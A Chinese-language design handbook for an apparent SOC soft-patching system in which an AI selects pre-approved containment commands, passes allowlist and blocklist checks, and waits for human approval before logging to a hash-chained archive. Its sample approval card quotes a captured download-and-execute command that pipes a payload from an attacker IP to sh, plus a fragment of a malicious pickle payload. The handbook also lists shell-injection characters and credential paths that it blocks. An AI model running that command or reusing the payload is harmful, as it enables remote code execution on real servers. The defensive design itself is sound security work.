# ShadowPatch v2 · 受控命令列表、黑白名单护栏与 SOC 审批归档手册

> 本文档专门落地 **阶段三（受控响应、人机协同与归档）** 的核心执行规范：
> 1. **人为预设的《受控命令列表（Command Catalog）》**：AI 只能在此列表中寻址并按槽位拼接路径/参数，绝不允许自由发明命令；
> 2. **白名单与黑名单禁区（Allowlist & Blocklist）**：明确哪些目录/接口可以碰、哪些核心系统与业务禁区绝对不可触碰；
> 3. **SOC 极速审批卡片规范（Justification Card）**：AI 如何将漏洞原理、流量+内存证据、命令选择理由写清楚，让 SOC 同事 10 秒内拍板；
> 4. **全链路留存归档规范（Immutable Archive）**：每一次软补丁从生成、审批、执行到回滚的完整归档格式。

---

## 1. 核心设计原则：为什么采用“受控命令列表 + 槽位拼接”？

在 48 小时 1-Day 空窗期内，当阶段二的探针（高危接口请求上下文 + 内存/进程监测）捕获到真实漏洞利用时，响应速度越快越好，但**生产环境的安全性绝不能妥协**。

因此，我们对 AI 执行层制定了四条硬性约束：
1. **命令列表人为设定（Pre-Defined Command Catalog）**：系统只允许执行安全与运维团队预先审定并录入字典的命令模板（按 `command_id` 唯一标识）。
2. **AI 仅负责“选号 + 填槽位”（Select & Fill Slots）**：AI 根据漏洞类型（如反序列化、子进程 RCE、SQL/模板注入、文件读取）从列表中挑选最匹配的 `command_id`，并将具体路径（`route_path` / `file_path`）、攻击源（`src_ip`）、异常进程（`child_pid`）或危险类名（`class_name`）填入预定义槽位。
3. **黑白名单代码强拦截（Hard Allowlist & Blocklist）**：拼接后的路径、IP、服务名必须先过确定性代码的白名单与黑名单校验。黑名单（禁区）拥有最高一票否决权。
4. **理由清晰、人类拍板、全量归档（Explainable, Human-Approved, Archived）**：AI 必须用自然语言向 SOC 同事写明“为什么执行这条命令、依据是什么、会不会影响正常业务、怎么回滚”，由 SOC 人工点击确认后方可执行，且全过程永久归档。

---

## 2. 人为设定的《受控命令列表（Command Catalog）》

命令列表按防御层次分为 **五大类（共 10 条核心标准模板）**，覆盖“网关路由层、运行时内存/RASP 层、异常进程处置层、主机/边界网络层、应用配置降级层”。每一条命令均強制绑定一条逆向**回滚命令（Rollback Command）**。

### 2.1 第一类：网关与高危路由层软补丁（L7 Gateway & Route Soft-Patch）

适用于：针对阶段一识别出的高危接口，在不重启后端服务的前提下，临时挂载参数过滤、限制 Content-Type 或临时降级关闭该非核心接口。

| 命令 ID | 命令名称 | 受控命令拼接模板 (`argv` 渲染格式) | 允许拼接的参数槽位 (Slots) | 配套一键回滚命令模板 |
|---|---|---|---|---|
| `CMD-GW-ROUTE-FILTER-01` | 高危接口特定参数/载荷特征热拦截 | `sp-gw-ctl rule add --vhost {vhost} --route {route_path} --method {http_method} --target-field {field_name} --block-regex {safe_pattern} --ttl {ttl} --tag {cve_id}` | `vhost`, `route_path`, `http_method`, `field_name`, `safe_pattern`, `ttl`, `cve_id` | `sp-gw-ctl rule del --tag {cve_id} --route {route_path}` |
| `CMD-GW-CTYPE-LOCK-02` | 高危接口禁用危险 Content-Type（防反序列化/XML） | `sp-gw-ctl ctype-deny --vhost {vhost} --route {route_path} --deny-mime {mime_type} --ttl {ttl} --tag {cve_id}` | `vhost`, `route_path`, `mime_type` (如 `application/x-java-serialized-object`), `ttl`, `cve_id` | `sp-gw-ctl ctype-allow --tag {cve_id} --route {route_path}` |
| `CMD-GW-ROUTE-MAINT-03` | 非核心高危接口临时静态降级（返回 503 维护提示） | `sp-gw-ctl route-degrade --vhost {vhost} --route {route_path} --method {http_method} --status 503 --ttl {ttl} --tag {cve_id}` | `vhost`, `route_path`, `http_method`, `ttl`, `cve_id` | `sp-gw-ctl route-restore --vhost {vhost} --route {route_path} --tag {cve_id}` |

### 2.2 第二类：运行时内存与 RASP 热补丁（Memory & Runtime Hot-Patch）

适用于：阶段二检测到内存存在**反序列化危险类加载、恶意反射调用、JNDI 外连或特定危险函数触发**时，直接向目标进程注入内存级拦截钩子。

| 命令 ID | 命令名称 | 受控命令拼接模板 (`argv` 渲染格式) | 允许拼接的参数槽位 (Slots) | 配套一键回滚命令模板 |
|---|---|---|---|---|
| `CMD-RASP-DENY-CLASS-01` | 内存反序列化/反射危险类热拉黑 | `sp-rasp-ctl hook add-class-blacklist --pid {service_pid} --class-name {class_fqn} --scope-route {route_path} --action block --ttl {ttl} --tag {cve_id}` | `service_pid`, `class_fqn` (如 `javax.naming.InitialContext`), `route_path`, `ttl`, `cve_id` | `sp-rasp-ctl hook remove --pid {service_pid} --tag {cve_id}` |
| `CMD-RASP-LOCK-EXEC-02` | 锁定指定服务进程的底层子进程创建能力 (`execve` 熔断) | `sp-rasp-ctl policy set-exec-guard --pid {service_pid} --allow-Fork false --scope-route {route_path} --ttl {ttl} --tag {cve_id}` | `service_pid`, `route_path`, `ttl`, `cve_id` | `sp-rasp-ctl policy unset-exec-guard --pid {service_pid} --tag {cve_id}` |

### 2.3 第三类：异常子进程与受污染内存止血（Process & Memory Containment）

适用于：阶段二内存探针已经抓到漏洞利用**正在派生异常子进程**（如反弹 Shell `/bin/sh`、`curl` 下载木马、无文件内存执行），需立即斩断恶意子进程树。

| 命令 ID | 命令名称 | 受控命令拼接模板 (`argv` 渲染格式) | 允许拼接的参数槽位 (Slots) | 配套一键回滚命令模板 |
|---|---|---|---|---|
| `CMD-PROC-KILL-CHILD-01` | 精准查杀由 Web 服务派生出的异常恶意子进程树 | `sp-proc-ctl kill-malicious-child --parent-pid {service_pid} --child-pid {malicious_child_pid} --verify-comm {expected_comm} --dump-mem-before-kill true` | `service_pid`, `malicious_child_pid`, `expected_comm` (如 `sh`, `curl`, `nc`) | *（止血类瞬时动作，执行前自动转储进程内存快照至归档库供取证）* |
| `CMD-MEM-ISOLATE-WORKER-02` | 摘除并优雅重启内存已被污染的单实例/容器节点 | `sp-node-ctl cordon-and-restart --service {service_name} --instance-id {instance_id} --preserve-heap-dump {dump_dir}` | `service_name`, `instance_id`, `dump_dir` | `sp-node-ctl uncordon --service {service_name} --instance-id {instance_id}` |

### 2.4 第四类：网络与攻击者身份精准封禁（Network & Identity Containment）

适用于：针对正在发起 1-Day 漏洞利用的源 IP、被盗用的认证会话，或漏洞触发的异常外连目标（如 JNDI/SSRF 恶意 C2 地址）进行精准阻断。

| 命令 ID | 命令名称 | 受控命令拼接模板 (`argv` 渲染格式) | 允许拼接的参数槽位 (Slots) | 配套一键回滚命令模板 |
|---|---|---|---|---|
| `CMD-FW-BAN-IP-01` | 封禁触发 1-Day 漏洞利用的外部攻击源 IP | `sp-fw-ctl block-ip --src {src_ip} --ttl {ttl} --reason {cve_id}` | `src_ip`, `ttl`, `cve_id` | `sp-fw-ctl unblock-ip --src {src_ip}` |
| `CMD-FW-DENY-EGRESS-02` | 阻断受影响服务向特定恶意外部地址发起反连 (防 SSRF/JNDI/反连) | `sp-fw-ctl block-egress --service {service_name} --dst-host {malicious_dst} --dst-port {dst_port} --ttl {ttl} --tag {cve_id}` | `service_name`, `malicious_dst`, `dst_port`, `ttl`, `cve_id` | `sp-fw-ctl unblock-egress --tag {cve_id}` |

### 2.5 第五类：应用层功能开关与文件权限热收敛（Feature Toggle & FS Guard）

适用于：官方 CVE 明确指出某项可选功能（如调试端点、自定义插件导入、某静态目录写权限）存在漏洞，通过热配置或沙箱目录只读挂载临时收敛暴露面。

| 命令 ID | 命令名称 | 受控命令拼接模板 (`argv` 渲染格式) | 允许拼接的参数槽位 (Slots) | 配套一键回滚命令模板 |
|---|---|---|---|---|
| `CMD-FS-RO-REMOUNT-01` | 将高危上传/模板目录临时切换为只读并禁止执行 (`noexec,ro`) | `sp-fs-ctl lock-dir --target-dir {app_sub_dir} --mode ro,noexec --ttl {ttl} --tag {cve_id}` | `app_sub_dir`, `ttl`, `cve_id` | `sp-fs-ctl unlock-dir --target-dir {app_sub_dir} --tag {cve_id}` |

---

## 3. 路径与参数拼接的白名单、黑名单规范（Guardrail Policy）

AI 在挑选上述命令并拼接路径（`{route_path}` / `{app_sub_dir}` / `{dump_dir}`）或参数（`{src_ip}` / `{service_pid}`）时，确定性代码闸门（Policy Gate）按以下规则严格把关：**不在白名单内不准拼，碰到黑名单禁区立即熔断拒绝！**

### 3.1 白名单（Allowlist —— 允许 AI 拼接的合法范围）

| 槽位类别 | 白名单约束规则 | 说明 |
|---|---|---|
| **Web 路由路径 (`{route_path}`)** | 1. 必须以业务 API 前缀开头（如 `/api/`、`/v1/`、`/v2/`、`/plugin/`、`/report/`）；<br>2. **必须属于阶段一针对该 CVE 判定出的《高危接口清单》**；<br>3. 仅允许字母、数字、`/`、`-`、`_`、`.`，严禁包含通配符 `*` 误伤全站。 | 防止 AI 扩大打击面，确保“哪个接口有漏洞，就只动哪个接口”。 |
| **文件系统路径 (`{app_sub_dir}` / `{dump_dir}`)** | 1. 业务子目录必须位于 `/opt/app/data/`、`/var/www/uploads/` 或 `/var/app/plugins/` 下；<br>2. 规则与快照输出目录必须位于 `/var/lib/shadowpatch/dumps/` 或 `/etc/shadowpatch/rules.d/` 下；<br>3. 经 `realpath` 解析后不得跳出上述父目录。 | 限制文件操作只能在指定沙箱与应用数据子目录内进行。 |
| **进程标识 (`{service_pid}` / `{malicious_child_pid}`)** | 1. `{service_pid}` 必须是资产清单中登记的受保护业务进程当前真实 PID；<br>2. `{malicious_child_pid}` 的父进程（PPID）必须等于 `{service_pid}`，且进程存活时间 $< 300\text{s}$。 | 确保只查杀刚由漏洞派生出来的短命恶意子进程，绝不误杀正常系统服务。 |
| **IP 地址 (`{src_ip}`)** | 必须是单个合法的外部公网 IPv4（`/32`）或 IPv6（`/128`）地址，且必须等于当前触发告警请求的真实源 IP。 | 严禁拼接大网段（如 `/8`、`/16`、`/24`），防止一刀切封掉整片运营商用户。 |

### 3.2 黑名单禁区（Blocklist —— 绝对不可触碰的红线）

任何拼接结果只要命中以下任一黑名单条目，系统**立即拦截该提议**，向安全团队发出越权告警，绝不执行：

1. **操作系统与基础设施禁区目录（OS & Infra Forbidden Paths）**
   - 根目录与系统核心目录：`/`、`/bin`、`/sbin`、`/usr`、`/lib`、`/lib64`、`/boot`、`/proc`、`/sys`、`/dev`
   - 系统配置与凭证目录：`/etc`（除 `/etc/shadowpatch/rules.d/` 外）、`/root`、`/home/*/.ssh`
   - 数据库与中间件底层数据目录：`/var/lib/mysql`、`/var/lib/postgresql`、`/var/lib/redis`、`/var/lib/docker`、`/var/lib/kubelet`
2. **核心业务生命线路由禁区（Business Lifeline Routes —— 禁止降级或阻断）**
   - 认证与单点登录：`/api/auth/login`、`/api/auth/token`、`/oauth2/*`、`/sso/*`
   - 核心交易与支付回调：`/api/v1/order/create`、`/api/v1/pay/callback`、`/api/v1/checkout`
   - 基础设施探活与监控：`/healthz`、`/readyz`、`/livez`、`/metrics`
   *(注：若上述核心生命线接口本身爆出 1-Day 漏洞，禁止使用“接口下线降级”命令，仅允许使用高精度的 `CMD-RASP-DENY-CLASS-01` 或 `CMD-PROC-KILL-CHILD-01` 并在 SOC 双人复核下执行)*。
3. **网络与 IP 禁区（Protected IP & Subnets —— 严禁封禁）**
   - 本地回环与内网保留网段：`127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`::1`
   - 公司基础设施白名单：API 网关 VIP、CDN 回源节点 IP 段、内部 DNS 服务器、堡垒机与办公网出口 IP。
4. **核心进程禁区（Protected Processes —— 严禁 Kill 或挂起）**
   - `PID <= 1000` 的系统进程、`systemd`、`init`、`sshd`、`dockerd`、`containerd`、`kubelet`、`nginx` 主进程、`mysqld`、`postgres`、`redis-server` 以及 ShadowPatch 自身守护进程。
5. **字符级黑名单（Forbidden Characters）**
   - 任何槽位值中严禁出现：`;`、`|`、`&`、`` ` ``、`$`、`(`、`)`、`>`、`<`、`*`（路由与路径槽位）、`..`、`\r`、`\n`、`\x00`。

---

## 4. SOC 审批卡片设计：让同事 10 秒看懂“为什么要执行这条命令”

为了让 SOC 值班同事无需去翻阅几千行日志或手动核对命令参数，AI 生成的审批单遵循 **“三段论 + 五要素”** 极简视图设计：

1. **第一眼看证据（发生了什么？）**：是哪个 CVE？哪个高危接口？请求里带了什么？**内存和进程里抓到了什么实锤？**
2. **第二眼看命令与护栏（AI 想干什么？）**：从命令列表里选了哪条命令？拼接了什么路径？**黑白名单检查过了吗？**
3. **第三眼看理由与回滚（为什么这么干？安不安全？）**：AI 用大白话解释**为什么选这条命令、对正常业务有没有影响、点错了怎么一键撤回**。

### 4.1 SOC 审批端标准展示模板（示例：Python 反序列化 + 异常子进程调用）

```markdown
# 🛡️ [ShadowPatch 软补丁待审批] 捕获 CVE-2026-9104 活跃漏洞利用

- **事件单号**：`INC-20261208-0089`  |  **生成时间**：`2026-12-08 13:40:05 (+08:00)`
- **关联漏洞**：`CVE-2026-9104`（`ml-model-serving` 组件 Pickle 反序列化远程代码执行）
- **命中高危接口**：`POST /api/v2/model/checkpoint-preview`（所在主机：`ai-infer-node-04`，PID：`31802`）

---

### 一、 漏洞原理与本次利用实锤证据（AI 综合研判置信度：99.2%）
1. **【漏洞原理（阶段一自查结论）】**
   `ml-model-serving < 1.8.2` 在 `/api/v2/model/checkpoint-preview` 接口解析元数据头时，未禁用 `pickle.loads` 的全局对象引入。官方修复方案为改用 `safetensors` 解析（研发预计 48h 后上线）。
2. **【本次 HTTP 请求上下文】**
   外部 IP `45.33.19.108` 发送 `POST /api/v2/model/checkpoint-preview`，请求体解 Base64 后检出恶意序列化操作码 `cposix\nsystem\n...`。
3. **【本次内存与进程状况检测（实锤！）】**
   - **反序列化探针**：捕获到工作线程正在内存中解析危险函数引用 `posix.system` 与 `subprocess.Popen`。
   - **子进程探针（eBPF）**：捕获到主进程 `PID 31802 (python3)` 突然尝试调用 `execve` 派生异常子进程 `PID 39104`：
     `Command: /bin/bash -c "wget -qO- http://45.33.19.108:8080/payload | sh"`
     *(注：内核探针已在 `execve` 入口将该恶意子进程挂起冻结，尚未造成实际破坏)*

---

### 二、 AI 申请执行的受控命令（选自预设《受控命令列表》）

#### ▶ 动作 1：查杀已挂起的恶意反弹 Shell 子进程
- **命令模板 ID**：`CMD-PROC-KILL-CHILD-01`
- **拼接后完整命令**：
  ```bash
  sp-proc-ctl kill-malicious-child --parent-pid 31802 --child-pid 39104 --verify-comm bash --dump-mem-before-kill true
  ```
- **回滚/补救说明**：查杀前自动将 `PID 39104` 内存转储至 `/var/lib/shadowpatch/dumps/INC-20261208-0089.core` 留存证据。

#### ▶ 动作 2：锁定该服务进程在 `/api/v2/model/checkpoint-preview` 上的子进程创建与危险反序列化类
- **命令模板 ID**：`CMD-RASP-DENY-CLASS-01`
- **拼接后完整命令**：
  ```bash
  sp-rasp-ctl hook add-class-blacklist --pid 31802 --class-name "posix.system,subprocess.Popen,os.popen" --scope-route "/api/v2/model/checkpoint-preview" --action block --ttl 48h --tag "CVE-2026-9104"
  ```
- **配套一键回滚命令**：
  ```bash
  sp-rasp-ctl hook remove --pid 31802 --tag "CVE-2026-9104"
  ```

#### ▶ 动作 3：封禁本次 1-Day 攻击源 IP（48 小时）
- **命令模板 ID**：`CMD-FW-BAN-IP-01`
- **拼接后完整命令**：
  ```bash
  sp-fw-ctl block-ip --src "45.33.19.108" --ttl 48h --reason "CVE-2026-9104"
  ```
- **配套一键回滚命令**：
  ```bash
  sp-fw-ctl unblock-ip --src "45.33.19.108"
  ```

---

### 三、 黑白名单安全护栏预检结果（Policy Gate：全部通过 ✅）
- [x] **白名单核验**：3 条命令 ID 均属于标准受控命令字典；路径 `/api/v2/model/checkpoint-preview` 属于阶段一登记的高危接口；`PID 39104` 确系 `PID 31802` 在 1 秒前派生的子进程。
- [x] **黑名单核验**：未触碰任何系统禁区目录；未触碰核心推理接口 `/api/v2/model/predict`；IP `45.33.19.108` 为外网独立 IP，非内网或网关 VIP；无任何 Shell 注入字符。

---

### 四、 AI 阐述：为什么要执行这组命令？（供 SOC 决策参考）
1. **为什么必须执行**：内存态已实锤捕获到 `pickle` 反序列化正在拉起 `/bin/bash` 执行外部下载脚本，属于典型的 1-Day RCE 攻击，不处置将导致服务器沦陷。
2. **为什么选这三条命令**：
   - `动作 1` 立即清除当前已被冻结的 `/bin/bash` 恶意子进程，解除当前请求威胁；
   - `动作 2` 在内存层精确禁止 `/api/v2/model/checkpoint-preview` 加载 `posix.system/subprocess.Popen` 等命令执行类，即便攻击者换 IP、换编码变种也无法再执行系统命令；
   - `动作 3` 封禁攻击者当前 IP，阻断其持续扫描。
3. **对正常业务有什么影响**：
   - **零中断**：无需重启 `ml-model-serving` 服务，核心模型在线推理接口 `/api/v2/model/predict` 完全不受影响；
   - 正常的模型预览只读取张量维度（`numpy/torch` 类型），绝不会在 `pickle` 中调用 `posix.system` 或 `bash`，因此**不会误杀正常用户请求**。

---
**签名摘要 (`proposal_sha256`)**：`8f3b29a17c6e54d0...`
**SOC 审批操作**： `[ ✅ 批准全部执行 ]`  `[ ⚙️ 勾选部分执行 ]`  `[ ❌ 驳回并标记误报 ]`
```

---

## 5. 全链路留存归档规范（Immutable Audit & Archive）

每一次事件无论最终是“SOC 批准执行”、“SOC 驳回”还是“48 小时到期回滚”，系统都会将全生命周期的所有制品落盘归档，确保**事后100%可追溯、可复盘、可合规审计**。

### 5.1 归档目录结构

```text
archive/
├── cve_assessments/                                # 阶段一：官方 CVE 理解与内部自查归档
│   └── 2026-12/
│       └── CVE-2026-9104-assessment.json           # 漏洞原理、是否存在漏洞、高危接口、官方修复方案
│
├── incidents/                                      # 阶段二 & 三：漏洞利用检测、命令审批与执行卷宗
│   └── 2026-12-08/
│       └── INC-20261208-0089-CVE-2026-9104/
│           ├── 01_telemetry_snapshot.json          # 触发时的 HTTP 请求上下文 + 内存调用栈 + 进程树快照
│           ├── 02_ai_proposal_and_reason.json      # AI 挑选的命令、拼接的参数、黑白名单校验单、执行理由
│           ├── 03_soc_approval_card.md             # SOC 同事审批时看到的完整 Markdown 快照（所见即所批）
│           ├── 04_soc_decision_receipt.json        # SOC 审批人账号、审批时间、数字签名、审批意见
│           ├── 05_execution_transcript.json        # 命令实际执行的 argv、返回值、标准输出/错误、耗时
│           ├── 06_memory_forensics.core            # （可选）查杀恶意子进程前自动保存的内存取证快照
│           └── 07_rollback_receipt.json            # 48h 后或官方补丁上线后执行回滚的时间与结果记录
│
└── audit_ledger.jsonl                              # 全局只追加（Append-Only）哈希链审计总账
```

### 5.2 归档总账（`audit_ledger.jsonl`）防篡改设计
每一条归档事件在写入 `audit_ledger.jsonl` 时，都会包含前一条记录的哈希值（`prev_entry_sha256`），构成一条不可篡改的本地哈希链：
- 谁在什么时间输入了哪条 CVE；
- AI 判断哪个接口存在风险；
- 哪一秒捕获到了什么请求和什么内存异常；
- AI 拼接了哪条受控命令、写了什么理由；
- 哪位 SOC 同事在几秒后点了同意；
- 命令执行输出了什么、什么时候撤除的软补丁；
**全部环环相扣、永久留存**。
